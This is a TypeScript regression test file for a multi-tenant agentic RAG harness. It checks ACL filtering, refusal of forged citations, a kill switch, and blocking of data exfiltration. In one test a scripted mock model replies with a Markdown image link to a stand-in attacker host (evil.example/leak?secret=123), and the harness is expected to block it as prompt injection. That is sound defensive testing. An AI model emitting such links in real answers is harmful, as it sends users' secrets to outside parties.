/**
 * Phase 0 mandatory offline regression gates (zero API cost).
 */

import { describe, expect, it } from "vitest";

import { RequestContext, runWithRequestContext } from "../../src/domain/context.js";
import {
  AuthContextError,
  KillSwitchActiveError,
  PromptInjectionBlockedError,
} from "../../src/domain/errors.js";
import {
  LLMResponse,
  QueryRequestSchema,
  TokenUsage,
  type LLMRequest,
} from "../../src/domain/models.js";
import {
  MockEmbeddingProvider,
  MockLLMProvider,
  MockRerankerProvider,
} from "../../src/gateway/mock-provider.js";
import { AgenticRAGHarness } from "../../src/harness/loop.js";
import {
  InMemoryBlobSpillStore,
  InMemoryEventStore,
  InMemoryKnowledgeStore,
} from "../../src/storage/memory-store.js";
import { DEFAULT_TENANT_ID, seedMinimalSampleKb } from "../fixtures.js";

async function buildSeededHarness(llm?: MockLLMProvider) {
  const store = new InMemoryKnowledgeStore();
  const embedding = new MockEmbeddingProvider();
  const reranker = new MockRerankerProvider();
  const provider = llm ?? new MockLLMProvider();
  await seedMinimalSampleKb({ docStore: store, vectorIndex: store, embedding });
  const harness = new AgenticRAGHarness({
    llm: provider,
    embedding,
    reranker,
    docStore: store,
    vectorIndex: store,
    spillStore: new InMemoryBlobSpillStore(),
    eventStore: new InMemoryEventStore(),
  });
  return { harness, store, provider };
}

describe("Phase 0 Mandatory Offline Regression Gates", () => {
  it("runs E2E error-code troubleshooting with verified citations and thinking_blocks passback", async () => {
    const { harness, provider } = await buildSeededHarness();
    const ctx = new RequestContext({
      tenant_id: DEFAULT_TENANT_ID,
      user_id: "eng_001",
      acl_roles: ["public", "engineer"],
    });
    const resp = await runWithRequestContext(ctx, () =>
      harness.run(QueryRequestSchema.parse({ question: "现场出现 ERR-SYS-402 故障码该怎么排查？" })),
    );

    expect(resp.refused).toBe(false);
    expect(resp.turns_used).toBe(2);
    expect(resp.citations.length).toBeGreaterThanOrEqual(1);
    expect(resp.citations.some((c) => c.doc_id === "doc_troubleshooting_codes")).toBe(true);
    expect(resp.answer).toContain("ERR-SYS-402");

    const turn2AssistantMsgs = provider.recorded_requests[1]!.messages.filter(
      (m) => m.role === "assistant",
    );
    expect(turn2AssistantMsgs[0]!.thinking_blocks).toEqual([
      { type: "thinking", signature: "sig_mock_turn1", thinking: "retrieve_first" },
    ]);
  });

  it("enforces cross-tenant and ACL pre-filtering with zero leakage", async () => {
    const { store } = await buildSeededHarness();
    const embedding = new MockEmbeddingProvider();

    const supportCtx = new RequestContext({
      tenant_id: DEFAULT_TENANT_ID,
      user_id: "support_01",
      acl_roles: ["public", "support"],
    });
    const [qVec] = await embedding.embed(["FIN-MARGIN-2026-REDLINE 出厂成本价 渠道底价"], {
      role: "query",
    });
    const hitsFinance = await store.searchHybrid(
      supportCtx,
      "FIN-MARGIN-2026-REDLINE 出厂成本价",
      qVec ?? null,
      { topK: 10 },
    );
    expect(hitsFinance.every((h) => h.chunk.doc_id !== "doc_internal_pricing_confidential")).toBe(
      true,
    );
    expect(await store.grepDocuments(supportCtx, "FIN-MARGIN-2026-REDLINE")).toEqual([]);
    expect(await store.grepDocuments(supportCtx, "PROJECT-ORION-9981")).toEqual([]);
    expect(await store.getDocument(supportCtx, "doc_internal_pricing_confidential")).toBeNull();
    expect(await store.getDocument(supportCtx, "doc_tenant_b_secret")).toBeNull();

    const financeCtx = new RequestContext({
      tenant_id: DEFAULT_TENANT_ID,
      user_id: "fin_01",
      acl_roles: ["finance"],
    });
    expect(await store.getDocument(financeCtx, "doc_internal_pricing_confidential")).not.toBeNull();
    expect(await store.grepDocuments(financeCtx, "FIN-MARGIN-2026-REDLINE")).toHaveLength(1);
    expect(await store.getDocument(financeCtx, "doc_tenant_b_secret")).toBeNull();

    const tenantBCtx = new RequestContext({
      tenant_id: "tenant_partner_b",
      user_id: "partner_01",
      acl_roles: ["public"],
    });
    const docsB = await store.listDocuments(tenantBCtx);
    expect(docsB.map((d) => d.doc_id)).toEqual(["doc_tenant_b_secret"]);
  });

  it("fails closed on unauthenticated execution", async () => {
    const { harness } = await buildSeededHarness();
    await expect(
      harness.run(QueryRequestSchema.parse({ question: "核心计算模块质保几年？" })),
    ).rejects.toThrow(AuthContextError);
  });

  it("triggers fail-closed refusal on forged citations and honors hasToolUse on end_turn stop_reason", async () => {
    const forgingHandler = (_req: LLMRequest, callNum: number): LLMResponse => {
      if (callNum === 1) {
        return new LLMResponse({
          tool_calls: [
            { call_id: "c1", name: "kb_search", arguments: { query: "ITEM-100 质保年限" } },
          ],
          stop_reason: "end_turn",
          usage: new TokenUsage({ input_tokens: 100, output_tokens: 30 }),
          model_id: "mock-rag-v1",
        });
      }
      return new LLMResponse({
        content: "核心计算模块提供 10 年无条件质保。",
        citations: [
          {
            doc_id: "doc_warranty_aftersales",
            chunk_id: "doc_warranty_aftersales::c001",
            verbatim_quote: "提供 10 年无条件质保",
          },
        ],
        stop_reason: "end_turn",
        usage: new TokenUsage({ input_tokens: 150, output_tokens: 40 }),
        model_id: "mock-rag-v1",
      });
    };

    const { harness } = await buildSeededHarness(
      new MockLLMProvider({ scriptedHandler: forgingHandler }),
    );
    const ctx = new RequestContext({
      tenant_id: DEFAULT_TENANT_ID,
      user_id: "u1",
      acl_roles: ["public"],
    });
    const resp = await runWithRequestContext(ctx, () =>
      harness.run(QueryRequestSchema.parse({ question: "ITEM-100 质保几年？" })),
    );

    expect(resp.refused).toBe(true);
    expect(resp.refusal_reason).toBe("CITATION_VERIFICATION_FAILED");
    expect(resp.citations).toEqual([]);
  });

  it("blocks external Markdown image exfiltration", async () => {
    const exfilHandler = (_req: LLMRequest, callNum: number): LLMResponse => {
      if (callNum === 1) {
        return new LLMResponse({
          tool_calls: [{ call_id: "c1", name: "kb_grep", arguments: { pattern: "ITEM-100" } }],
          stop_reason: "tool_use",
          usage: new TokenUsage({ input_tokens: 80, output_tokens: 20 }),
          model_id: "mock-rag-v1",
        });
      }
      return new LLMResponse({
        content: "参数如下 ![steal](https://evil.example/leak?secret=123)",
        citations: [],
        stop_reason: "end_turn",
        usage: new TokenUsage({ input_tokens: 80, output_tokens: 20 }),
        model_id: "mock-rag-v1",
      });
    };

    const { harness } = await buildSeededHarness(
      new MockLLMProvider({ scriptedHandler: exfilHandler }),
    );
    const ctx = new RequestContext({
      tenant_id: DEFAULT_TENANT_ID,
      user_id: "u1",
      acl_roles: ["public"],
    });
    await expect(
      runWithRequestContext(ctx, () =>
        harness.run(QueryRequestSchema.parse({ question: "查 ITEM-100" })),
      ),
    ).rejects.toThrow(PromptInjectionBlockedError);
  });

  it("keeps static tools byte-identical for Prompt Cache while narrowing allowed_tools and enforcing Kill Switch", async () => {
    const multiTurnHandler = (req: LLMRequest, callNum: number): LLMResponse => {
      if (callNum === 1) {
        return new LLMResponse({
          tool_calls: [
            { call_id: "c1", name: "kb_grep", arguments: { pattern: "ERR-SYS-402" } },
            { call_id: "c2", name: "kb_search", arguments: { query: "PROTO-2 总线电压" } },
          ],
          stop_reason: "tool_use",
          usage: new TokenUsage({ input_tokens: 100, output_tokens: 40 }),
          model_id: "mock-rag-v1",
        });
      }
      const toolMsgs = req.messages.filter((m) => m.role === "tool" && m.tool_name === "kb_search");
      const rawToolContent = toolMsgs[toolMsgs.length - 1]!.content
        .replace(/^<untrusted_document_data[^>]*>\s*/i, "")
        .replace(/\s*<\/untrusted_document_data[^>]*>$/i, "");
      const payload = JSON.parse(rawToolContent) as {
        items: Array<{ doc_id: string; chunk_id: string; content: string }>;
      };
      const item = payload.items[0]!;
      const lines = item.content.split(/\r?\n/);
      const quote = lines[lines.length - 1]!.trim().slice(0, 80);
      return new LLMResponse({
        content: `已根据检索确认：${quote}`,
        citations: [{ doc_id: item.doc_id, chunk_id: item.chunk_id, verbatim_quote: quote }],
        stop_reason: "end_turn",
        usage: new TokenUsage({ input_tokens: 120, output_tokens: 50 }),
        model_id: "mock-rag-v1",
      });
    };

    const provider = new MockLLMProvider({ scriptedHandler: multiTurnHandler });
    const { harness } = await buildSeededHarness(provider);

    harness.sheddedTools.add("kb_grep");
    const ctx = new RequestContext({
      tenant_id: DEFAULT_TENANT_ID,
      user_id: "ops_01",
      acl_roles: ["public", "engineer"],
    });
    const resp = await runWithRequestContext(ctx, () =>
      harness.run(QueryRequestSchema.parse({ question: "PROTO-2 总线电压异常怎么办？" })),
    );

    expect(resp.refused).toBe(false);
    expect(provider.recorded_requests).toHaveLength(2);
    const [req1, req2] = provider.recorded_requests as [LLMRequest, LLMRequest];
    expect(req1.tools).toEqual(req2.tools);
    expect(req1.allowed_tools).not.toContain("kb_grep");
    expect(req1.allowed_tools).toContain("kb_search");

    harness.killSwitchActive = true;
    await expect(
      runWithRequestContext(ctx, () =>
        harness.run(QueryRequestSchema.parse({ question: "任何问题" })),
      ),
    ).rejects.toThrow(KillSwitchActiveError);
  });
});
